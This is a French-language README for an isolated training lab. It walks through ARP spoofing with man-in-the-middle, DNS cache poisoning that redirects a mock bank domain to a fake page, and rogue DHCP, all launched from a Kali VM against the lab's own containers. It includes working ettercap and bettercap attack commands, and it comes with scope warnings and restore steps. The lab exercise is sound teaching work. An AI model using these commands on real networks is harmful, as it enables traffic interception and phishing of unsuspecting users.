# Scénarios d'attaque — VM Kali (Personne 2)

> ⚠️ **Périmètre** : ces scripts sont prévus **uniquement** pour le labo isolé `VMnet2`
> (`172.20.0.0/24`, host-only), contre tes propres machines (`victim .10`,
> `resolver .53`, `realweb .50`). Ne les utilise sur aucun autre réseau.

## Prérequis

- Labo de la Personne 1 déployé sur `lab-host` (`make IFACE=ens37 up`) et `make check` OK.
- VM Kali connectée à VMnet2 avec l'IP statique `172.20.0.66`.
- Interface VMnet2 sur Kali : vérifier avec `ip a` (souvent `eth1`). Adapter `IFACE`.

## Préparation (une fois)

```bash
export IFACE=eth1
sudo bash scripts/prepare.sh
```

## Scénario 1 — ARP spoofing + MITM

```bash
export IFACE=eth1
sudo bash scripts/capture.sh start arp_before "arp"
sudo bash scripts/attack_arp.sh
sudo bash scripts/capture.sh stop arp_before
```

Depuis `lab-host` :

```bash
docker exec victim ip neigh
```

✅ Preuve attendue : l'entrée `172.20.0.53` affiche l'adresse MAC de Kali.

Capture pendant l'attaque :

```bash
sudo bash scripts/capture.sh start arp_attack "arp"
# ... laisser tourner quelques secondes ...
sudo bash scripts/capture.sh stop arp_attack
```

Arrêt : `sudo bash scripts/restore.sh`.

Alternative équivalente (ettercap) :

```bash
ettercap -T -M arp:remote /172.20.0.10// /172.20.0.53//
```

## Scénario 2 — DNS cache poisoning

Le MITM du scénario 1 doit rester actif.

⚠️ Docker utilise un DNS interne (`127.0.0.11`) qui fait les requêtes depuis l'hôte.
Il faut forcer le résolveur direct dans la victime (une fois) :

```bash
echo nameserver 172.20.0.53 | docker exec -i victim tee /etc/resolv.conf
```

```bash
sudo bash scripts/capture.sh start dns_attack "port 53"
sudo bash scripts/attack_dns.sh
```

Depuis `lab-host` ou Kali :

```bash
docker exec victim getent hosts bank.lab.test
```

✅ Preuve attendue : `172.20.0.66` (IP de Kali) au lieu de `172.20.0.50`, et la victime
charge la page `FAUX SITE` depuis `http://bank.lab.test/`.

Arrêt : `sudo bash scripts/restore.sh`, puis `make check` sur `lab-host`.

Alternative bettercap :

```bash
bettercap -iface $IFACE -eval "set dns.spoof.domains bank.lab.test www.lab.test; set dns.spoof.address 172.20.0.66; dns.spoof on"
```

## Scénario 3 — Rogue DHCP

⚠️ VMnet2 n'a **pas de DHCP** : il faut d'abord coordonnner avec la Personne 1
(activer un DHCP légitime sur lab-host, ou isoler l'attaque sur un segment dédié).
Sans cela, le scénario n'est pas démontrable.

Une fois le DHCP légitime présent :

```bash
sudo bash scripts/capture.sh start dhcp_attack "port 67 or port 68"
sudo bash scripts/attack_dhcp.sh
```

✅ Preuve attendue : la victime reçoit un bail avec `DNS = 172.20.0.66` (option 6).

Arrêt : `sudo bash scripts/restore.sh`.

## Restauration systématique

Après **chaque** scénario :

```bash
sudo bash scripts/restore.sh
# puis sur lab-host :
make check
```

Les captures `.pcap` sont dans `captures/`. Filtres Wireshark utiles : `arp`, `dns`,
`bootp`/`dhcp`.
